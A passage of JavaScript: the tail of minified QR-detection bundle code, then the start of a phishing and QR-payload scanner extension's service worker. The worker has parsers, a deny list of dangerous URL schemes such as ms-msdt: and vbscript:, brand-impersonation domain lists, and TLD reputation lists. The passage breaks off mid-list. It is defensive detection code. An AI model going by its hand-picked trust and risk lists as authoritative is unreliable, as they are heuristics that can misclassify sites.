Q=0,V=!1,R=[0,0,0,0,0],U0=function(Z){var W0=s.get(Z,U);if(W0===V)Q++;else{R=[R[1],R[2],R[3],R[4],Q],Q=1,V=W0;var T0=c(R)/7,SE=Math.abs(R[0]-T0)<T0&&Math.abs(R[1]-T0)<T0&&Math.abs(R[2]-3*T0)<3*T0&&Math.abs(R[3]-T0)<T0&&Math.abs(R[4]-T0)<T0&&!W0,He=c(R.slice(-3))/3,kE=Math.abs(R[2]-He)<He&&Math.abs(R[3]-He)<He&&Math.abs(R[4]-He)<He&&W0;if(SE){var Ha=Z-R[3]-R[4],zt=Ha-R[2],De={startX:zt,endX:Ha,y:U},_t=E.filter(function(Bx){return zt>=Bx.bottom.startX&&zt<=Bx.bottom.endX||Ha>=Bx.bottom.startX&&zt<=Bx.bottom.endX||zt<=Bx.bottom.startX&&Ha>=Bx.bottom.endX&&R[2]/(Bx.bottom.endX-Bx.bottom.startX)<n&&R[2]/(Bx.bottom.endX-Bx.bottom.startX)>l});_t.length>0?_t[0].bottom=De:E.push({top:De,bottom:De})}if(kE){var Ga=Z-R[4],Ut=Ga-R[3],De={startX:Ut,y:U,endX:Ga},_t=D.filter(function(dx){return Ut>=dx.bottom.startX&&Ut<=dx.bottom.endX||Ga>=dx.bottom.startX&&Ut<=dx.bottom.endX||Ut<=dx.bottom.startX&&Ga>=dx.bottom.endX&&R[2]/(dx.bottom.endX-dx.bottom.startX)<n&&R[2]/(dx.bottom.endX-dx.bottom.startX)>l});_t.length>0?_t[0].bottom=De:D.push({top:De,bottom:De})}}},D0=-1;D0<=s.width;D0++)U0(D0);u.push.apply(u,E.filter(function(Z){return Z.bottom.y!==U&&Z.bottom.y-Z.top.y>=2})),E=E.filter(function(Z){return Z.bottom.y===U}),B.push.apply(B,D.filter(function(Z){return Z.bottom.y!==U})),D=D.filter(function(Z){return Z.bottom.y===U})},F=0;F<=s.height;F++)y(F);u.push.apply(u,E.filter(function(U){return U.bottom.y-U.top.y>=2})),B.push.apply(B,D);var g=u.filter(function(U){return U.bottom.y-U.top.y>=2}).map(function(U){var Q=(U.top.startX+U.top.endX+U.bottom.startX+U.bottom.endX)/4,V=(U.top.y+U.bottom.y+1)/2;if(s.get(Math.round(Q),Math.round(V))){var R=[U.top.endX-U.top.startX,U.bottom.endX-U.bottom.startX,U.bottom.y-U.top.y+1],U0=c(R)/R.length,D0=A({x:Math.round(Q),y:Math.round(V)},[1,1,3,1,1],s);return{score:D0,x:Q,y:V,size:U0}}}).filter(function(U){return!!U}).sort(function(U,Q){return U.score-Q.score}).map(function(U,Q,V){if(Q>a)return null;var R=V.filter(function(D0,Z){return Q!==Z}).map(function(D0){return{x:D0.x,y:D0.y,score:D0.score+Math.pow(D0.size-U.size,2)/U.size,size:D0.size}}).sort(function(D0,Z){return D0.score-Z.score});if(R.length<2)return null;var U0=U.score+R[0].score+R[1].score;return{points:[U].concat(R.slice(0,2)),score:U0}}).filter(function(U){return!!U}).sort(function(U,Q){return U.score-Q.score});if(g.length===0)return null;var p=i(g[0].points[0],g[0].points[1],g[0].points[2]),S=p.topRight,z=p.topLeft,O=p.bottomLeft,_=v(s,B,S,z,O),T=[];_&&T.push({alignmentPattern:{x:_.alignmentPattern.x,y:_.alignmentPattern.y},bottomLeft:{x:O.x,y:O.y},dimension:_.dimension,topLeft:{x:z.x,y:z.y},topRight:{x:S.x,y:S.y}});var k=m(s,S),N=m(s,z),w=m(s,O),G=v(s,B,k,N,w);return G&&T.push({alignmentPattern:{x:G.alignmentPattern.x,y:G.alignmentPattern.y},bottomLeft:{x:w.x,y:w.y},topLeft:{x:N.x,y:N.y},topRight:{x:k.x,y:k.y},dimension:G.dimension}),T.length===0?null:T}e.locate=h;function v(s,u,E,B,D){var y,F,g;try{y=r(B,E,D,s),F=y.dimension,g=y.moduleSize}catch{return null}var p={x:E.x-B.x+D.x,y:E.y-B.y+D.y},S=(o(B,D)+o(B,E))/2/g,z=1-3/S,O={x:B.x+z*(p.x-B.x),y:B.y+z*(p.y-B.y)},_=u.map(function(k){var N=(k.top.startX+k.top.endX+k.bottom.startX+k.bottom.endX)/4,w=(k.top.y+k.bottom.y+1)/2;if(s.get(Math.floor(N),Math.floor(w))){var G=[k.top.endX-k.top.startX,k.bottom.endX-k.bottom.startX,k.bottom.y-k.top.y+1],U=c(G)/G.length,Q=A({x:Math.floor(N),y:Math.floor(w)},[1,1,1],s),V=Q+o({x:N,y:w},O);return{x:N,y:w,score:V}}}).filter(function(k){return!!k}).sort(function(k,N){return k.score-N.score}),T=S>=15&&_.length?_[0]:O;return{alignmentPattern:T,dimension:F}}})]).default})});var FE=rx(Dn=>{"use strict";var a7=Symbol.for("react.transitional.element"),l7=Symbol.for("react.fragment");function mE(x,e,t){var a=null;if(t!==void 0&&(a=""+t),e.key!==void 0&&(a=""+e.key),"key"in e){t={};for(var l in e)l!=="key"&&(t[l]=e[l])}else t=e;return e=t.ref,{$$typeof:a7,type:x,key:a,ref:e!==void 0?e:null,props:t}}Dn.Fragment=l7;Dn.jsx=mE;Dn.jsxs=mE});var La=rx((_7,hE)=>{"use strict";hE.exports=FE()});var pE=Px(Ot(),1),bE=Px(nE(),1);var fc=Px(oE(),1),u0=Px(Ot(),1);




// TabScan Background Service Worker — TabScan-ML-v3.0 + Continuous Looping Feedback Learner

const DEFAULT_SETTINGS = {
  enabled: true,
  alertOnlyOnUnsafeOrSuspicious: true,
  autoScanQr: true,
  autoScanLinks: true,
  inspectLinksOnHover: true,
  unshortenLinks: true,
  liveThreatFeed: true,
  enableFeedbackLoop: true,
  autoHostBackupOnRisk: false,
  popupDurationMs: 14000,
  allowlistDomains: [],
  enableNvidiaSummary: true,
  nvidiaApiKey: "",
  nvidiaModel: "nvidia/nemotron-3.5-lightning-30b-a3b",
};

const DANGEROUS_SCHEMES = [
  "javascript:",
  "data:",
  "vbscript:",
  "file:",
  "blob:",
  "filesystem:",
  "about:",
];

const RISKY_APP_SCHEMES = [
  "intent:",
  "android-app:",
  "itms-apps:",
  "ms-msdt:",
  "search-ms:",
];

const FILE_EXTENSIONS = new Set([
  "js", "mjs", "cjs", "ts", "tsx", "jsx", "json", "jsonc", "md", "mdx", "txt",
  "log", "csv", "tsv", "xml", "yml", "yaml", "toml", "ini", "cfg", "conf",
  "env", "lock", "html", "htm", "css", "scss", "sass", "less", "svg", "png",
  "jpg", "jpeg", "gif", "webp", "ico", "bmp", "mp4", "webm", "mp3", "wav",
  "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "py", "pyc", "rb", "go",
  "rs", "java", "kt", "swift", "dart", "cpp", "cxx", "cc", "hpp", "cs", "php",
  "sh", "bash", "zsh", "ps1", "bat", "cmd", "sql", "db", "sqlite", "wasm",
  "map", "vue", "svelte", "astro", "prisma", "graphql", "proto", "nix", "tf",
  "hcl", "gradle", "bak", "tmp", "tar", "gz", "tgz", "bz2", "xz", "rar", "7z",
  "dmg", "pkg", "deb", "rpm", "apk", "ipa", "exe", "msi", "dll", "so", "dylib",
  "class", "jar", "war", "rst", "tex", "bib", "woff", "woff2", "ttf", "otf",
  "eot", "beta", "alpha", "rc", "local", "example", "sample", "dist", "min",
  "spec", "test",
]);

function unescapeWifi(val) {
  return val
    .replace(/\\;/g, ";")
    .replace(/\\:/g, ":")
    .replace(/\\,/g, ",")
    .replace(/\\\\/g, "\\");
}

function parseWifi(raw) {
  const body = raw.slice(5);
  const fields = {};
  const re = /([TSPH]):((?:\\.|[^;])*);?/gi;
  let match;
  while ((match = re.exec(body)) !== null) {
    const key = match[1].toUpperCase();
    const val = unescapeWifi(match[2] ?? "");
    if (key === "S") fields.ssid = val;
    if (key === "T") fields.encryption = val || "nopass";
    if (key === "P") fields.password = val;
    if (key === "H") fields.hidden = val;
  }
  const ssid = fields.ssid || "Unnamed Network";
  const enc = (fields.encryption || "nopass").toUpperCase();
  const sec = enc === "NOPASS" || enc === "NONE" ? "Open (Unencrypted)" : enc;
  return {
    type: "wifi",
    label: "Wi-Fi Network Config",
    summary: `Connect to "${ssid}" (${sec})`,
    raw,
    fields: {
      SSID: ssid,
      Security: sec,
      Password: fields.password ? "•••••••• (present)" : "None",
      Hidden: fields.hidden === "true" ? "Yes" : "No",
    },
  };
}

function parsePayment(raw) {
  if (raw.toLowerCase().startsWith("upi://")) {
    const fields = {};
    try {
      const u = new URL(raw);
      const pa = u.searchParams.get("pa") || "Unknown VPA";
      const pn = u.searchParams.get("pn") || "Unnamed Payee";
      const am = u.searchParams.get("am");
      const cu = u.searchParams.get("cu") || "INR";
      const tn = u.searchParams.get("tn");
      fields.Protocol = "UPI Payment";
      fields["Payee Name"] = pn;
      fields["Payee ID"] = pa;
      if (am) fields.Amount = `${am} ${cu}`;
      if (tn) fields.Note = tn;
      return {
        type: "payment",
        label: "UPI Payment Request",
        summary: am
          ? `Pay ${am} ${cu} to ${pn} (${pa})`
          : `UPI payment to ${pn} (${pa})`,
        raw,
        fields,
      };
    } catch {
      return {
        type: "payment",
        label: "UPI Payment Request",
        summary: raw,
        raw,
        fields: { Protocol: "UPI", Raw: raw },
      };
    }
  }
  const m = raw.match(/^(bitcoin|ethereum|solana|litecoin|tron|ton):([^?]+)(?:\?(.*))?$/i);
  const net = m ? m[1].toUpperCase() : "CRYPTO";
  const addr = m ? m[2] : raw;
  const params = m?.[3] ? new URLSearchParams(m[3]) : null;
  const amount = params?.get("amount") || params?.get("value");
  const fields = { Network: net, Address: addr };
  if (amount) fields.Amount = amount;
  return {
    type: "payment",
    label: `${net} Payment URI`,
    summary: amount
      ? `Send ${amount} ${net} to ${addr.slice(0, 14)}...`
      : `${net} wallet address ${addr.slice(0, 18)}...`,
    raw,
    fields,
  };
}

function parseVcard(raw) {
  const fields = {};
  let embeddedUrl;
  for (const line of raw.split(/\r?\n/)) {
    const fn = line.match(/^FN(?:;[^:]*)?:(.+)$/i);
    if (fn) fields.Name = fn[1].trim();
    const org = line.match(/^ORG(?:;[^:]*)?:(.+)$/i);
    if (org) fields.Organization = org[1].trim().replace(/;+$/, "");
    const tel = line.match(/^TEL(?:;[^:]*)?:(.+)$/i);
    if (tel && !fields.Phone) fields.Phone = tel[1].trim();
    const email = line.match(/^EMAIL(?:;[^:]*)?:(.+)$/i);
    if (email && !fields.Email) fields.Email = email[1].trim();
    const url = line.match(/^URL(?:;[^:]*)?:(.+)$/i);
    if (url && !fields.Website) fields.Website = url[1].trim();
    const note = line.match(/^NOTE(?:;[^:]*)?:(.+)$/i);
    if (note && !embeddedUrl) {
      const m = note[1].match(/https?:\/\/[^\s"'<>]+/i);
      if (m) embeddedUrl = m[0];
    }
  }
  const name = fields.Name || fields.Organization || "Contact Card";
  return {
    type: "contact",
    label: "vCard Contact",
    summary: fields.Email ? `${name} (${fields.Email})` : name,
    raw,
    url: fields.Website || embeddedUrl,
    fields,
  };
}

function parseMecard(raw) {
  const fields = {};
  for (const part of raw.slice(7).split(";")) {
    const idx = part.indexOf(":");
    if (idx === -1) continue;
    const k = part.slice(0, idx).toUpperCase();
    const v = part.slice(idx + 1).trim();
    if (!v) continue;
    if (k === "N") fields.Name = v.replace(",", " ");
    if (k === "TEL") fields.Phone = v;
    if (k === "EMAIL") fields.Email = v;
    if (k === "URL") fields.Website = v;
    if (k === "ORG") fields.Organization = v;
  }
  const name = fields.Name || "Contact Card";
  return {
    type: "contact",
    label: "MECARD Contact",
    summary: fields.Phone ? `${name} (${fields.Phone})` : name,
    raw,
    url: fields.Website,
    fields,
  };
}

function parseCalendar(raw) {
  const fields = {};
  const sum = raw.match(/SUMMARY:([^\r\n]+)/i);
  const start = raw.match(/DTSTART(?:;[^:]*)?:([^\r\n]+)/i);
  const loc = raw.match(/LOCATION:([^\r\n]+)/i);
  const desc = raw.match(/DESCRIPTION:([^\r\n]+)/i);
  if (sum) fields.Event = sum[1].trim();
  if (start) fields.Start = start[1].trim();
  if (loc) fields.Location = loc[1].trim();
  const urlMatch = `${loc?.[1] || ""} ${desc?.[1] || ""}`.match(/https?:\/\/[^\s"'<>]+/i);
  return {
    type: "calendar",
    label: "Calendar Event",
    summary: fields.Event || "Calendar invite",
    raw,
    url: urlMatch?.[0],
    fields,
  };
}

function parseSms(raw) {
  const stripped = raw.replace(/^smsto:/i, "").replace(/^sms:/i, "");
  let recipient = "";
  let body = "";
  const qIdx = stripped.indexOf("?");
  if (qIdx !== -1 && /^sms:/i.test(raw)) {
    recipient = stripped.slice(0, qIdx).trim();
    body = (new URLSearchParams(stripped.slice(qIdx + 1)).get("body") || "").trim();
  } else {
    const [r, ...rest] = stripped.split(":");
    recipient = (r || "").trim();
    body = rest.join(":").trim();
  }
  const fields = { Recipient: recipient || "Unknown" };
  if (body) fields.Message = body;
  const embedded = body.match(/https?:\/\/[^\s"'<>]+/i);
  return {
    type: "sms",
    label: "SMS Trigger",
    summary: body ? `Send SMS to ${recipient}: "${body.slice(0, 60)}"` : `Compose SMS to ${recipient}`,
    raw,
    url: embedded?.[0],
    fields,
  };
}

function parseEmail(raw) {
  if (/^MATMSG:/i.test(raw)) {
    const to = raw.match(/TO:([^;]*)/i)?.[1] || "Unknown";
    const sub = raw.match(/SUB:([^;]*)/i)?.[1] || "";
    const body = raw.match(/BODY:([^;]*)/i)?.[1] || "";
    const fields = { To: to };
    if (sub) fields.Subject = sub;
    if (body) fields.Body = body;
    const embedded = body.match(/https?:\/\/[^\s"'<>]+/i);
    return {
      type: "email",
      label: "Email Trigger",
      summary: sub ? `Email ${to} — "${sub}"` : `Email ${to}`,
      raw,
      url: embedded?.[0],
      fields,
    };
  }
  try {
    const u = new URL(raw);
    const to = decodeURIComponent(u.pathname || "Unknown");
    const sub = u.searchParams.get("subject") || "";
    const body = u.searchParams.get("body") || "";
    const fields = { To: to };
    if (sub) fields.Subject = sub;
    const embedded = body.match(/https?:\/\/[^\s"'<>]+/i);
    return {
      type: "email",
      label: "Email Link",
      summary: sub ? `Email ${to} — "${sub}"` : `Email ${to}`,
      raw,
      url: embedded?.[0],
      fields,
    };
  } catch {
    return {
      type: "email",
      label: "Email Link",
      summary: raw,
      raw,
      fields: { Raw: raw },
    };
  }
}

function normalizeUrlInput(input) {
  const t = (input || "").trim();
  if (!t) return null;
  if (/^hxxps?:\/\//i.test(t)) {
    return t.replace(/^hxxp/i, "http");
  }
  if (/^https?:\/\//i.test(t)) return t;
  // IPv4 bare URL e.g. 192.168.1.50/login or 203.0.113.5:8080/auth
  if (/^(?:\d{1,3}\.){3}\d{1,3}(?::\d{1,5})?(?:[/:?#]\S*)?$/i.test(t)) {
    return `http://${t}`;
  }
  // Bare domain with any valid 2-24 char TLD (not a file extension or version string)
  if (
    /^(?:www\.)?[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?(?:\.[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?)*\.[a-z]{2,24}(?::\d{1,5})?(?:[/:?#]\S*)?$/i.test(
      t
    ) &&
    !t.includes(" ")
  ) {
    const host = t.split(/[/:?#]/)[0].toLowerCase();
    const parts = host.split(".");
    const tld = parts[parts.length - 1] || "";
    if (
      !host.startsWith("www.") &&
      (FILE_EXTENSIONS.has(tld) || (parts[0] && /^v?\d+$/i.test(parts[0])))
    ) {
      return null;
    }
    return `https://${t}`;
  }
  return null;
}

function parsePayload(rawContent) {
  const t = (rawContent || "").trim();
  const lower = t.toLowerCase();

  for (const scheme of DANGEROUS_SCHEMES) {
    if (lower.startsWith(scheme)) {
      return {
        type: "dangerous_scheme",
        label: `Executable / Dangerous Scheme (${scheme.replace(":", "")})`,
        summary: `Attempts to execute or load via ${scheme}`,
        raw: t,
        fields: { Scheme: scheme, Preview: t.slice(0, 120) },
      };
    }
  }

  for (const scheme of RISKY_APP_SCHEMES) {
    if (lower.startsWith(scheme)) {
      return {
        type: "app_deeplink",
        label: `App Deep-Link (${scheme.replace(":", "")})`,
        summary: `Triggers external app handler (${t.slice(0, 80)})`,
        raw: t,
        fields: { Scheme: scheme, Preview: t.slice(0, 120) },
      };
    }
  }

  if (/^otpauth:\/\//i.test(t)) {
    return {
      type: "otpauth",
      label: "2FA Authenticator Provisioning",
      summary: "Configures a 2FA/OTP token in your authenticator app",
      raw: t,
      fields: { URI: t.slice(0, 90) },
    };
  }

  if (/^WIFI:/i.test(t)) return parseWifi(t);
  if (/^(upi:\/\/|bitcoin:|ethereum:|solana:|litecoin:|tron:|ton:)/i.test(t)) {
    return parsePayment(t);
  }
  if (/^BEGIN:VCARD/i.test(t)) return parseVcard(t);
  if (/^MECARD:/i.test(t)) return parseMecard(t);
  if (/BEGIN:VEVENT/i.test(t)) return parseCalendar(t);
  if (/^(smsto:|sms:)/i.test(t)) return parseSms(t);
  if (/^tel:/i.test(t)) {
    const num = t.slice(4).trim();
    return {
      type: "phone",
      label: "Phone Dial Trigger",
      summary: `Dial ${num}`,
      raw: t,
      fields: { Number: num },
    };
  }
  if (/^(mailto:|MATMSG:)/i.test(t)) return parseEmail(t);
  if (/^geo:/i.test(t)) {
    const coords = t.slice(4).split("?")[0];
    return {
      type: "geo",
      label: "Geographic Location",
      summary: `Map coordinates ${coords}`,
      raw: t,
      fields: { Coordinates: coords },
    };
  }

  const normalized = normalizeUrlInput(t);
  if (normalized) {
    try {
      const u = new URL(normalized);
      return {
        type: "url",
        label: "Web Link (URL)",
        summary: `${u.hostname}${u.pathname === "/" ? "" : u.pathname}`,
        raw: t,
        url: normalized,
        defanged: /^hxxps?:\/\//i.test(t),
        fields: {
          Protocol: u.protocol.replace(":", "").toUpperCase(),
          Host: u.hostname,
          Path: u.pathname || "/",
          ...(u.search ? { Query: u.search.slice(0, 80) } : {}),
        },
      };
    } catch {
      // fall through
    }
  }

  const embeddedMatch = t.match(/h(?:tt|xx)ps?:\/\/[^\s"'<>]+/i);
  const embeddedUrl = embeddedMatch
    ? embeddedMatch[0].replace(/^hxxp/i, "http")
    : undefined;
  return {
    type: "text",
    label: embeddedUrl ? "Text with Embedded Link" : "Plain Text",
    summary: t.length > 100 ? `${t.slice(0, 100)}…` : t,
    raw: t,
    url: embeddedUrl,
    fields: {
      Length: `${t.length} characters`,
      ...(embeddedUrl ? { "Embedded URL": embeddedUrl } : {}),
    },
  };
}

const MODEL_VERSION = "TabScan-ML-v3.0";

const BRANDS = [
  { brand: "github", officialDomains: ["github.com", "github.dev", "github.blog", "github.community", "githubusercontent.com", "githubassets.com", "githubstatus.com", "githubnext.com", "ghcr.io", "git.io"], allowTypoMatch: true },
  { brand: "paypal", officialDomains: ["paypal.com", "paypal.me", "paypalobjects.com", "braintreepayments.com"], allowTypoMatch: true },
  { brand: "google", officialDomains: ["google.com", "google.dev", "google.org", "google.co.in", "google.co.uk", "google.co.jp", "google.ca", "google.de", "google.fr", "google.com.au", "google.com.br", "googleapis.com", "googleusercontent.com", "gstatic.com", "googlevideo.com", "googlesource.com", "googleblog.com", "gmail.com", "youtube.com", "youtu.be", "android.com", "chrome.com", "chromium.org", "firebase.google.com", "web.dev", "g.co"], allowTypoMatch: true },
  { brand: "microsoft", officialDomains: ["microsoft.com", "microsoft.net", "microsoftonline.com", "live.com", "office.com", "office365.com", "outlook.com", "azure.com", "visualstudio.com", "xbox.com", "bing.com", "msn.com", "skype.com", "aka.ms", "windows.net", "sharepoint.com", "onedrive.com", "linkedin.com"], allowTypoMatch: true },
  { brand: "apple", officialDomains: ["apple.com", "apple.news", "icloud.com", "me.com", "mzstatic.com", "apple-cloudkit.com", "cdn-apple.com", "swift.org"], allowTypoMatch: true },
  { brand: "icloud", officialDomains: ["icloud.com", "apple.com", "me.com"], allowTypoMatch: true },
  { brand: "amazon", officialDomains: ["amazon.com", "amazon.in", "amazon.co.uk", "amazon.de", "amazon.fr", "amazon.ca", "amazon.co.jp", "amazon.com.au", "amazon.es", "amazon.it", "amazonaws.com", "aws.amazon.com", "amzn.to", "amzn.eu", "cloudfront.net", "primevideo.com", "twitch.tv"], allowTypoMatch: true },
  { brand: "netflix", officialDomains: ["netflix.com", "nflxext.com", "nflximg.net", "nflxvideo.net", "fast.com"], allowTypoMatch: true },
  { brand: "chase", officialDomains: ["chase.com", "jpmorgan.com", "jpmorganchase.com"], allowTypoMatch: true },
  { brand: "bankofamerica", officialDomains: ["bankofamerica.com", "bofa.com", "ml.com"], allowTypoMatch: true },
  { brand: "wellsfargo", officialDomains: ["wellsfargo.com"], allowTypoMatch: true },
  { brand: "citibank", officialDomains: ["citibank.com", "citi.com"], allowTypoMatch: true },
  { brand: "capitalone", officialDomains: ["capitalone.com"], allowTypoMatch: true },
  { brand: "coinbase", officialDomains: ["coinbase.com"], allowTypoMatch: true },
  { brand: "binance", officialDomains: ["binance.com", "binance.us", "bnbchain.org"], allowTypoMatch: true },
  { brand: "metamask", officialDomains: ["metamask.io", "consensys.io", "consensys.net"], allowTypoMatch: true },
  { brand: "phantom", officialDomains: ["phantom.app", "phantom.com"], allowTypoMatch: true },
  { brand: "ledger", officialDomains: ["ledger.com"], allowTypoMatch: true },
  { brand: "trezor", officialDomains: ["trezor.io"], allowTypoMatch: true },
  { brand: "kraken", officialDomains: ["kraken.com"], allowTypoMatch: true },
  { brand: "dropbox", officialDomains: ["dropbox.com", "dropboxusercontent.com", "dropboxstatic.com", "db.tt"], allowTypoMatch: true },
  { brand: "instagram", officialDomains: ["instagram.com", "cdninstagram.com", "instagr.am"], allowTypoMatch: true },
  { brand: "facebook", officialDomains: ["facebook.com", "fb.com", "fbcdn.net", "meta.com", "messenger.com", "threads.net"], allowTypoMatch: true },
  { brand: "whatsapp", officialDomains: ["whatsapp.com", "whatsapp.net", "wa.me"], allowTypoMatch: true },
  { brand: "telegram", officialDomains: ["telegram.org", "t.me"], allowTypoMatch: true },
  { brand: "discord", officialDomains: ["discord.com", "discord.gg", "discordapp.com"], allowTypoMatch: true },
  { brand: "linkedin", officialDomains: ["linkedin.com", "licdn.com", "lnkd.in"], allowTypoMatch: true },
  { brand: "dhl", officialDomains: ["dhl.com", "dhl.de", "dhl.co.uk"], allowTypoMatch: false },
  { brand: "fedex", officialDomains: ["fedex.com"], allowTypoMatch: true },
  { brand: "usps", officialDomains: ["usps.com"], allowTypoMatch: false },
  { brand: "ups", officialDomains: ["ups.com"], allowTypoMatch: false },
  { brand: "steam", officialDomains: ["steampowered.com", "steamcommunity.com", "steamstatic.com", "valvesoftware.com"], allowTypoMatch: true },
  { brand: "roblox", officialDomains: ["roblox.com", "rbxcdn.com"], allowTypoMatch: true },
  { brand: "adobe", officialDomains: ["adobe.com", "adobelogin.com"], allowTypoMatch: true },
  { brand: "docusign", officialDomains: ["docusign.com", "docusign.net"], allowTypoMatch: true },
  { brand: "stripe", officialDomains: ["stripe.com"], allowTypoMatch: true },
  { brand: "revolut", officialDomains: ["revolut.com"], allowTypoMatch: true },
  { brand: "venmo", officialDomains: ["venmo.com"], allowTypoMatch: true },
  { brand: "cashapp", officialDomains: ["cash.app"], allowTypoMatch: true },
  { brand: "openai", officialDomains: ["openai.com", "chatgpt.com"], allowTypoMatch: true },
  { brand: "chatgpt", officialDomains: ["chatgpt.com", "openai.com"], allowTypoMatch: true },
  { brand: "hdfcbank", officialDomains: ["hdfcbank.com", "hdfc.com"], allowTypoMatch: true },
  { brand: "icicibank", officialDomains: ["icicibank.com", "icici.com"], allowTypoMatch: true },
  { brand: "sbibank", officialDomains: ["sbi.co.in", "onlinesbi.sbi"], allowTypoMatch: false },
  { brand: "paytm", officialDomains: ["paytm.com", "paytm.in"], allowTypoMatch: true },
  { brand: "phonepe", officialDomains: ["phonepe.com"], allowTypoMatch: true },
];

// Multi-tenant hosting & form platforms: NEVER blindly trusted because anyone can host phishing pages on them!
const MULTI_TENANT_HOSTS = new Set([
  "github.io", "gitlab.io", "pages.dev", "workers.dev", "vercel.app",
  "netlify.app", "firebaseapp.com", "web.app", "azurewebsites.net",
  "herokuapp.com", "onrender.com", "railway.app", "fly.io", "supabase.co",
  "wordpress.com", "blogspot.com", "wixsite.com", "weebly.com", "notion.site",
  "canva.site", "sites.google.com", "forms.gle", "docs.google.com",
  "drive.google.com", "storage.googleapis.com", "s3.amazonaws.com",
  "ngrok-free.app", "ngrok.io", "trycloudflare.com", "loca.lt", "duckdns.org",
  "ddns.net", "no-ip.com", "glitch.me", "replit.app", "replit.dev",
  "000webhostapp.com", "webflow.io", "carrd.co", "ipfs.io", "pinata.cloud",
  "codepen.io", "codesandbox.io", "huggingface.co",
]);

// Verified root reputable domains (multi-tenant platforms intentionally excluded!)
const TRUSTED_DOMAINS = new Set([
  ...BRANDS.flatMap((b) => b.officialDomains),
  "gitlab.com", "bitbucket.org", "codeberg.org", "sourceforge.net",
  "stackoverflow.com", "stackexchange.com", "superuser.com", "serverfault.com",
  "npmjs.com", "npmjs.org", "yarnpkg.com", "pnpm.io", "pypi.org",
  "python.org", "nodejs.org", "deno.com", "deno.land", "bun.sh",
  "rust-lang.org", "crates.io", "go.dev", "golang.org", "typescriptlang.org",
  "reactjs.org", "react.dev", "vuejs.org", "angular.dev", "angular.io",
  "svelte.dev", "nextjs.org", "vitejs.dev", "tailwindcss.com", "webpack.js.org",
  "mozilla.org", "mdn.mozilla.org", "w3.org", "whatwg.org", "ietf.org",
  "docker.com", "docker.io", "kubernetes.io", "cloudflare.com", "cloudflare.net",
  "vercel.com", "netlify.com", "heroku.com", "render.com", "railway.app",
  "digitalocean.com", "linode.com", "hetzner.com", "supabase.com",
  "firebase.com", "mongodb.com", "postgresql.org", "redis.io", "elastic.co",
  "datadoghq.com", "sentry.io", "postman.com", "jetbrains.com",
  "atlassian.com", "atlassian.net", "jira.com", "trello.com", "linear.app",
  "figma.com", "framer.com", "webflow.com", "replit.com", "kaggle.com",
  "arxiv.org", "ieee.org", "acm.org", "apache.org", "linux.org", "ubuntu.com",
  "debian.org", "archlinux.org", "redhat.com", "gnu.org", "kernel.org",
  "openssl.org", "letsencrypt.org", "brave.com", "opera.com", "vivaldi.com",
  "arc.net", "manus.im", "manus.computer", "anthropic.com", "claude.ai",
  "perplexity.ai", "deepmind.google", "mistral.ai", "cohere.com", "nvidia.com",
  "amd.com", "intel.com", "qualcomm.com", "notion.so", "slack.com", "zoom.us",
  "calendly.com", "canva.com", "miro.com", "airtable.com", "asana.com",
  "monday.com", "clickup.com", "hubspot.com", "salesforce.com", "zendesk.com",
  "intercom.com", "mailchimp.com", "twilio.com", "sendgrid.com", "shopify.com",
  "squarespace.com", "wix.com", "wordpress.org", "ghost.org", "medium.com",
  "substack.com", "dev.to", "hashnode.dev", "producthunt.com", "ycombinator.com",
  "behance.net", "dribbble.com", "unsplash.com", "pexels.com", "shutterstock.com",
  "box.com", "wetransfer.com", "1password.com", "bitwarden.com", "proton.me",
  "protonmail.com", "fastmail.com", "cloudflare-dns.com", "wikipedia.org",
  "wikimedia.org", "wiktionary.org", "wikidata.org", "archive.org",
  "britannica.com", "bbc.com", "bbc.co.uk", "nytimes.com", "reuters.com",
  "apnews.com", "theguardian.com", "washingtonpost.com", "wsj.com",
  "bloomberg.com", "ft.com", "economist.com", "forbes.com", "techcrunch.com",
  "theverge.com", "wired.com", "arstechnica.com", "cnn.com", "npr.org",
  "espn.com", "imdb.com", "rottentomatoes.com", "spotify.com", "soundcloud.com",
  "vimeo.com", "disneyplus.com", "hulu.com", "max.com", "crunchyroll.com",
  "reddit.com", "redd.it", "x.com", "twitter.com", "signal.org",
  "mastodon.social", "bsky.app", "pinterest.com", "tiktok.com", "snapchat.com",
  "quora.com", "goodreads.com", "coursera.org", "edx.org", "udemy.com",
  "khanacademy.org", "duolingo.com", "mit.edu", "stanford.edu", "harvard.edu",
  "berkeley.edu", "ox.ac.uk", "cam.ac.uk", "who.int", "un.org", "nih.gov",
  "cdc.gov", "nasa.gov", "usa.gov", "irs.gov", "gov.uk", "gov.in", "nic.in",
  "ebay.com", "etsy.com", "walmart.com", "target.com", "bestbuy.com",
  "costco.com", "ikea.com", "flipkart.com", "myntra.com", "swiggy.com",
  "zomato.com", "uber.com", "lyft.com", "airbnb.com", "booking.com",
  "expedia.com", "trip.com", "tripadvisor.com", "ticketmaster.com",
  "razorpay.com", "wise.com", "squareup.com", "americanexpress.com",
  "visa.com", "mastercard.com", "schwab.com", "fidelity.com", "vanguard.com",
  "robinhood.com", "axisbank.com", "kotak.com",
]);

const TRUSTED_SUFFIXES = [
  ".gov", ".edu", ".mil", ".int", ".ac.uk", ".gov.uk", ".gov.in", ".nic.in",
  ".edu.in", ".ac.in", ".edu.au", ".gov.au", ".gc.ca", ".edu.sg", ".gov.sg",
];

const HIGH_ABUSE_TLDS = new Set([
  "tk", "ml", "ga", "cf", "gq", "zip", "mov", "top", "xyz", "click", "work",
  "loan", "buzz", "surf", "monster", "icu", "cam", "rest", "quest", "kim",
  "country", "stream", "gdn", "men", "cfd", "sbs", "cyou", "mom", "bond",
  "lat", "autos", "boats", "yachts", "homes",
]);

const ELEVATED_RISK_TLDS = new Set([
  "cc", "pw", "ws", "club", "online", "site", "vip", "live", "pro", "info",
  "biz", "ru", "su", "cn", "support", "center", "help", "digital", "agency",
  "zone", "services", "solutions", "space", "fun", "win", "bid", "trade",
]);

const STANDARD_REPUTABLE_TLDS = new Set([
  "com", "org", "net", "io", "dev", "app", "ai", "co", "edu", "gov", "mil",
  "uk", "de", "fr", "ca", "au", "jp", "in", "nl", "se", "ch", "sg", "nz",
]);

const SECOND_LEVEL_TLDS = new Set([
  "co.uk", "org.uk", "ac.uk", "gov.uk", "co.in", "org.in", "gov.in", "nic.in",
  "ac.in", "edu.in", "com.au", "edu.au", "gov.au", "com.br", "co.jp", "co.nz",
  "com.sg", "gov.sg", "edu.sg", "com.mx",
]);

const SAFE_BRAND_WORDS = new Set([
